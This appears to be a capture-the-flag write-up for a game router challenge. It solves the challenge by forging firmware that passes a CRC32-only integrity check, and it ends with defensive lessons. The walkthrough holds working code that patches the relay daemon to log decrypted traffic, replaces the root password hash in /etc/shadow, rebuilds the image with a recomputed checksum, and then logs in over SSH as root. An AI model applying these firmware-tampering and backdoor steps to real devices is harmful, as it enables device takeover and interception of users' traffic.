# OBJECTIVE 20 – FrostLink Router #
| | |
|---|---|
| **Difficulty** | ❄️❄️❄️❄️ |
| **Category** | Hardware — firmware reverse engineering |
| **Tools** | `squashfs-tools`, Python, `openssl`, SOIC-8 clip / CH341A |
| **Weakness (CWE)** | [CWE-347 — Improper Signature Verification](https://cwe.mitre.org/data/definitions/347.html) · report finding [**NP-20**](PENTEST-REPORT.md#np-20) |

[Direct Link](https://router-wsrqurl4o2sw7.gx.holidayhackchallenge.com/)  <!-- instance-specific: use your own -->
## OBJECTIVE : ##
> Tangle Coalbox is working a case on a strange router in the King's Chamber. Get inside it, find out what it's been broadcasting, and enter the flag in your badge. The router opens after five completed challenges and a full chat with Tangle.

## HINT: ##
<details>
  <summary>Hint provided for Objective 20</summary>
  
>- The firmware living on the flash chip is the real router, header and all. Extract it, and look for what it validates before it trusts a new image.
</details>

## Attack chain at a glance
```mermaid
flowchart TD
    A[Dump SPI flash via SOIC-8 clip] --> B["Parse FRST header + SquashFS"]
    B --> C["Confirm integrity = CRC32 only<br/>(no signature)"]
    C --> D[unsquashfs → find frostlinkd + static uplink.key]
    D --> E[Patch relay to dump feed + plant root password]
    E --> F[Repack + recompute CRC32 → portal accepts]
    F --> G[Flash → SSH root → read ALL beacon → flag]
```

## PROCEDURE : ##

The challenge is a firmware-update **integrity** problem: the router accepts a new image after checking only a CRC32, so a tampered image can be made to pass. We abuse that to boot a modified firmware that leaks the satellite feed it relays.

The bench is a hardware mini-game — dump the flash chip to recover the image.  To extract the firmware follow these steps:
- Unscrew the four screws on the top cover using the **screwdriver**
- Connect the **SOIC-8 clip** with the open end of the jaws facing the right hand side
- Select a target voltage of **3.3V** and click on **Download Flash**  - this gives you a file `frostlink-fw-v2.2.3.bin`

<img width="1154" height="861" alt="image" src="https://github.com/user-attachments/assets/51716d38-d850-4ff5-9038-4a28f7f9ea3e" />

To gain command-line diagnostic access, follow these steps (However, this is not necessary to solve the objective):
- Connect the **USB-TTL adapter**
- Connect jumper wires as follows:
  - GND to GND  (Voltage ground is always common)
  - TX to RXD  (The transmitting pin on the chip should connect to the recieving pin on the USB adapter)
  - RX to TXD  (Vice-versa)
  - VCC to 3V3  (The board uses a 3.3V supply voltage.  Keep the 5V pin on the USB adapter unconnected)


We can use `xxd` or a tool like [HexEdit](https://hexed.it/) to have a closer look at [the firmware file](Assets/firmware_arm.1.2.4.bin), and two magic numbers jump out:

<img width="614" height="109" alt="Screenshot 2026-12-27 122221" src="https://github.com/user-attachments/assets/6e9acc54-e28d-4436-893e-796c274f8321" />

- `46 52 53 54` = **`FRST`** at offset `0x00` — a custom FrostLink wrapper.
- `68 73 71 73` = **`hsqs`** at offset `0x10` — the little-endian [SquashFS](https://en.wikipedia.org/wiki/SquashFS) superblock magic (`0x73717368`).

So the layout is a **16-byte header, then a SquashFS filesystem**.  The header is composed of the following 16 bytes:

| Off | Len | Bytes | Meaning |
|-----|-----|-------|---------|
| 0x00 | 4 | `46 52 53 54` | magic `"FRST"` |
| 0x04 | 4 | `56 16 bc 00` | payload size, LE u32 = `0x00bc1656` = 12,326,486 |
| 0x08 | 4 | `05 6e 71 b2` | **Checksum of the payload** (LE u32) = `0xb2716e05` |
| 0x0C | 4 | `01 00 00 00` | version (LE u32 = 1) |

The size field (`0x04`) exactly equals the SquashFS `bytes_used` and `filesize − 16`, which confirms the header is 16 bytes and the payload is the whole SquashFS. That leaves the field at `0x08` as the only integrity check — so **what algorithm is it?**  The field is 4 bytes, which rules out any real signature or SHA/MD5 hash and points at a 32-bit checksum (CRC32 / Adler-32). We can quickly test CRC32 of the payload against the stored value with a short Python script:

```python
# analyze.py
import struct, zlib
d = open("frostlink-fw-v2.2.3.bin", "rb").read()
stored   = struct.unpack("<I", d[8:12])[0]        # the 0x08 field
computed = zlib.crc32(d[16:]) & 0xffffffff         # CRC32 of everything after the header
print(f"stored   = {stored:#010x}")
print(f"crc32    = {computed:#010x}")
print("MATCH" if stored == computed else "no match")
```
```
stored   = 0xb2716e05
crc32    = 0xb2716e05
MATCH
```

**There it is!  The image is "validated" by a plain CRC32 of the payload.** There is no cryptographic signature. Anyone who can read the firmware can also forge a new one — recompute the CRC32 and the device will trust it. *That is the vulnerability the hint pointed at.*
 
Next we need to extract the SquashFS portion from the .bin file (i.e. by dropping the 16 bit header) - we can simply delete the first 16 bits in HexEdit and download the resulting file.  We can extract the contents using the `unsquashfs` command in Linux:

```bash
unsquashfs -d rootfs /mnt/Downloads/frostlink-fw-v2.2.3_squashfs
```

This creates a directory named `rootfs` with all the files that compose the original firmware file.  Looking around through this directory we quickly find `/opt/frostlink` which sounds interestign and contains the following files:

```bash
cd rootfs/opt/frostlink
ls -la
#  frostlinkd            <- the relay daemon (Python)
#  frostlink_proto.py    <- the FLNK packet codec
#  uplink.key            <- 32-byte AES-256 key  (!!)
#  satellite.conf        <- listen port 9477, sat_id FL-00147
#  clients.conf          <- downlink roster (jfrost-tablet, icecam-07, thermostat-b2, "ALL")
#  announce-mgmt-ip
```

The first few lines of `frostlink_proto.py` conveniently gives us the format of the Frostlink protocol:

```
"""FrostLink Protocol (FLNK) codec used by frostlinkd.

Wire format:
    0x00  4   Magic "FLNK"
    0x04  2   Version (LE uint16, currently 1)
    0x06  2   Msg type (LE uint16: 0x01 telemetry, 0x02 command, 0x03 beacon)
    0x08  8   Timestamp (unix epoch, LE uint64)
    0x10  16  IV (random per packet)
    0x20  ..  Ciphertext: AES-256-CBC(key=uplink.key, iv=above) of a JSON
              payload, PKCS#7 padded
```

The `frostlinkd` daemon listens on the satellite uplink, **decrypts each packet with `uplink.key`**, reads the inner `recipient`, and forwards it to downlink clients (`"ALL"` = everyone). The key being a static file *inside the firmware* means whoever has the firmware can decrypt the feed. But the beacon *content* is live satellite traffic — it isn't stored in the image — so we need the router running and leaking plaintext.

To achieve this we need to patch `frostlinkd` so that, right after it decrypts a packet, it dumps the cleartext JSON to `/dev/console`, syslog, and `/tmp/frostlink_broadcast.json`. Also set a **known root password** in `/etc/shadow`.

Open `rootfs/opt/frostlink/frostlinkd` and find the `handle()` method and insert the 'dump' block:
 
```python
    def handle(self, datagram: bytes, out: socket.socket) -> None:
        """Decode one inbound packet and forward it to its recipient(s).
        
        Re-encrypts with a fersh IV so the downloink ciphertext differs from
        the uplink even for an identical payload.
        """
        try:
            pkt = proto.decode(self.key, datagram)
        except proto.ProtocolError as e:
            log.warning("dropping uplink packet: %s", e)
            return
        self.rx += 1

        # INTERCEPT PAYLOAD — dump every decrypted packet in the clear
        try:
            import json as _json
            _line = "FROSTLINK-BROADCAST %s" % _json.dumps(pkt.payload)
            log.warning(_line)                                   # -> syslog / logread
            try:
                with open("/dev/console", "w") as _c:            # -> serial console
                    _c.write(_line + "\n")
            except OSError:
                pass
            with open("/tmp/frostlink_broadcast.json", "a") as _f:
                _f.write(_json.dumps(pkt.payload) + "\n")         # -> file we can 'cat'
        except Exception as _e:
            log.warning("broadcast-dump error: %s", _e)
        # END INTERCEPT

        targets = self._resolve(pkt.recipient)
        if not targets:
            log.debug("no downlink route for recipient %r", pkt.recipient)
            return

        for addr in targets:
            relayed = proto.encode(
                self.key, pkt.msg_type, pkt.payload, timestamp=pkt.timestamp
            )
            out.sendto(relayed, addr)
            self.tx += 1
        log.debug("relayed type=0x%02x recipient=%s -> %d client(s)",
                  pkt.msg_type, pkt.recipient, len(targets))
```


Next we need to plant a known root password.  By digging around the extracted filesystem a bit further we find that the firmware ships with [Dropbear SSH](https://matt.ucc.asn.au/dropbear/dropbear.html).  It's config file (in `/etc/config/dropbear` tells us that `option RootPasswordAuth 'on'`  which means that the router accepts password-based SSH logins for the `root` user.  The password for the `root` user (or rather - its hash) is stored in `/etc/shadow` and dropbear compares the user input to the password stored in this file.  Therefore we can simply change the password hash in `/etc/shadow` to the hash of a password we know such as **frostlink**.

```bash
└─$ cat ~/rootfs/etc/config/dropbear 
config dropbear
        option PasswordAuth 'on'
        option RootPasswordAuth 'on'
        option Port '22'
        # No `option Interface` — listen on all interfaces. The stock default binds
        # only 'lan', which this platform doesn't have (management is 'mgmt'/eth0).

└─$ sudo cat ~/rootfs/etc/shadow
root:$6$qVZCMSoHwpYoeCTA$SnSWphpSsicPajM4S6JT4SouEOEkwHYznkw4GbsAtroJl5Gy0T4BKhnrJvyvkxKD4Ym07aXDqmWO1SYsaIE5U0:0:0:99999:7:::
daemon:*:0:0:99999:7:::
ftp:*:0:0:99999:7:::
network:*:0:0:99999:7:::
nobody:*:0:0:99999:7:::
ntp:x:0:0:99999:7:::
dnsmasq:x:0:0:99999:7:::
logd:x:0:0:99999:7:::
ubus:x:0:0:99999:7:::
ntp:x:0:0:99999:7:::
dnsmasq:x:0:0:99999:7:::
logd:x:0:0:99999:7:::
ubus:x:0:0:99999:7:::
                                                                                                                                                                                                                                           
└─$ openssl passwd -6 'frostlink'  # '-6' indicates a  SHA-512 crypt which matches the $6$ format in the original /etc/shadow file
$6$yx1jgY9CIfGq2EQp$M6LXSVBRvRps7T51QZBB06pzu2luvOdjIDYhJZ50ZqTyfJPk1qRIsrhiXOKj8O3eE93Z62kw5O8KIovtd9g0.1
                                                                                                                                                                                                                                           
└─$ sudo nano ~/rootfs/etc/shadow
                                                                                                                                                                                                                                           
└─$ sudo cat ~/rootfs/etc/shadow
root:$6$yx1jgY9CIfGq2EQp$M6LXSVBRvRps7T51QZBB06pzu2luvOdjIDYhJZ50ZqTyfJPk1qRIsrhiXOKj8O3eE93Z62kw5O8KIovtd9g0.1:0:0:99999:7:::
daemon:*:0:0:99999:7:::
ftp:*:0:0:99999:7:::
network:*:0:0:99999:7:::
nobody:*:0:0:99999:7:::
ntp:x:0:0:99999:7:::
dnsmasq:x:0:0:99999:7:::
logd:x:0:0:99999:7:::
ubus:x:0:0:99999:7:::
ntp:x:0:0:99999:7:::
dnsmasq:x:0:0:99999:7:::
logd:x:0:0:99999:7:::
ubus:x:0:0:99999:7:::
```

Now we can re-compress the SquashFS with the same parameters that the original used:

```bash
sudo mksquashfs rootfs new.squashfs -comp xz -b 262144 -noappend -all-root
```

Next we need to add the `FRST` header back with a valid CRC32 checksum, file size and version:

```python
# build_fw.py
import struct, zlib
sq  = open("new.squashfs", "rb").read()
crc = zlib.crc32(sq) & 0xffffffff
hdr = struct.pack("<4sIII", b"FRST", len(sq), crc, 1)   # magic, size, CRC32, version
open("frostlink-fw-tamper.bin", "wb").write(hdr + sq)
print(f"built frostlink-fw-tamper.bin  size={len(sq)}  crc={crc:#010x}")
```

```bash
└─$ sudo chmod +X build_fw.py
└─$ python build_fw.py  
built frostlink-fw-tamper.bin  size=12382208  crc=0xd639aa2d
```

This generated the new firmware, with our planted root password, dump block and valid CRC32: [frostlink-fw-tamper.bin](Assets/frostlink-fw-tamper.bin).

Back in the Frostlink Router Portal, we can now upload our tampered firmware file using the **Flash Firmware** button.  After a few seconds the status flips to **CUSTOM / SAT LINK UP / SSH UP**.

<img width="760" height="837" alt="image" src="https://github.com/user-attachments/assets/71056ab7-7805-42c1-85d2-2a55229f9732" />

We can now simply ssh into the router at the management IP address as `root` with the password we planted earlier:

```bash
└─$ ssh root@136.80.97.38
The authenticity of host '136.80.97.38 (136.80.97.38)' can't be established.
ED25519 key fingerprint is: SHA256:tMkuQFHIBvJ1ANNRMDYrRh/B2rNDog9HfXwPLjmhmVE
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '136.80.97.38' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
root@136.80.97.38's password: 


BusyBox v1.36.1 (2026-10-22 21:58:03 UTC) built-in shell (ash)

  ___             _   _    _      _
 | __| _ ___ __ _| |_| |  (_)_ _ | |__
 | _| '_/ _ (_-<|  _| |__| | ' \| / /
 |_||_| \___/__/ \__|____|_|_||_|_\_\
 FrostLink Ground Router  fw v2.2.3
 ------------------------------------
root@frostlink-gw-0147:~# 
```

The decrypted feed is now waiting for us at `/tmp/frostlink_broadcast.json`

```bash
root@frostlink-gw-0147:~# ls /tmp/
TZ                        dnsmasq.cfg01411c.d       hosts                     log                       resolv.conf.d             shm                       tmp
board.json                etc                       lib                       odhcpd-piofolder          root                      state
dhcp.leases               frostlink_broadcast.json  lock                      resolv.conf               run                       sysinfo
root@frostlink-gw-0147:~# cat /tmp/frostlink_broadcast.json
{"sat_id": "FL-00147", "recipient": "jfrost-tablet", "lat": 89.96954, "lon": -93.03576, "rssi": -50, "targets": 1189}
{"sat_id": "FL-00147", "recipient": "thermostat-b2", "lat": 89.46978, "lon": -1.85061, "rssi": -60, "targets": 384}
{"sat_id": "FL-00147", "recipient": "icecam-07", "lat": 89.16479, "lon": -92.66264, "rssi": -72, "targets": 954}
{"sat_id": "FL-00147", "recipient": "thermostat-b2", "lat": 89.11757, "lon": -121.72092, "rssi": -58, "targets": 1018}
{"sat_id": "FL-00147", "recipient": "thermostat-b2", "lat": 89.57003, "lon": 152.80228, "rssi": -78, "targets": 1034}
{"sat_id": "FL-00147", "recipient": "thermostat-b2", "lat": 89.4678, "lon": 23.07764, "rssi": -52, "targets": 445}
{"sat_id": "FL-00147", "recipient": "ALL", "status": "NOMINAL", "directive": "frostlink{c0ld_w4r_in_the_c10uds}"}
{"sat_id": "FL-00147", "recipient": "thermostat-b2", "lat": 89.13557, "lon": -110.13138, "rssi": -50, "targets": 999}
{"sat_id": "FL-00147", "recipient": "thermostat-b2", "lat": 89.25759, "lon": -97.99831, "rssi": -74, "targets": 100}
{"sat_id": "FL-00147", "recipient": "jfrost-tablet", "lat": 89.96381, "lon": 60.52505, "rssi": -81, "targets": 981}
{"sat_id": "FL-00147", "recipient": "thermostat-b2", "lat": 89.89641, "lon": 142.36325, "rssi": -71, "targets": 791}
{"sat_id": "FL-00147", "recipient": "icecam-07", "lat": 89.19876, "lon": 81.64786, "rssi": -40, "targets": 443}
{"sat_id": "FL-00147", "recipient": "ALL", "status": "NOMINAL", "directive": "frostlink{c0ld_w4r_in_the_c10uds}"}
{"sat_id": "FL-00147", "recipient": "jfrost-tablet", "lat": 89.14527, "lon": -14.96348, "rssi": -55, "targets": 1084}
{"sat_id": "FL-00147", "recipient": "jfrost-tablet", "lat": 89.11416, "lon": -106.33648, "rssi": -50, "targets": 752}
{"sat_id": "FL-00147", "recipient": "thermostat-b2", "lat": 89.50582, "lon": 6.27615, "rssi": -42, "targets": 800}
```

One of the messages stands out as our flag:

```json
{"sat_id":"FL-00147","recipient":"ALL","status":"NOMINAL","directive":"frostlink{c0ld_w4r_in_the_c10uds}"}
```



## LESSONS LEARNED : ##

- **A checksum is not a signature.** CRC32 (or any non-cryptographic hash) proves a transfer wasn't *corrupted*, never that it wasn't *tampered with* — it's trivially recomputed. Firmware/update verification must use a digital signature (e.g. Ed25519/RSA over the image) with the public key fused in hardware or a read-only boot stage, and secure-boot should refuse unsigned images.
- **Secrets in firmware aren't secret.** A static AES key shipped inside the image (`uplink.key`) is readable by anyone who dumps the flash (SOIC-8 clip, JTAG, or the vendor's own *Extract* button). Symmetric keys for a fleet should be per-device and provisioned, not baked into a shared image; sensitive config belongs in a secure element, not the rootfs.
- **Physical/console access collapses the trust boundary.** Exposed test pads (SPI, UART) let an investigator extract firmware and read a bootloader env in minutes. Production boards should disable/lock debug interfaces and the U-Boot console, and encrypt at-rest data partitions.
- **Default/placed credentials + always-on SSH.** `RootPasswordAuth on` listening on all interfaces means one firmware tweak yields remote root. Management planes should be isolated, key-only, and off by default.


 #
[<<< Previous Objective (19 - Prishing)](OBJECTIVE%2019%20-%20Prishing.md)|.........................................................| [Next Objective (21 - FrostLink Sabotage) >>>](OBJECTIVE%2021%20-%20Frostlink%20Sabotage.md)|
:-|--|-:
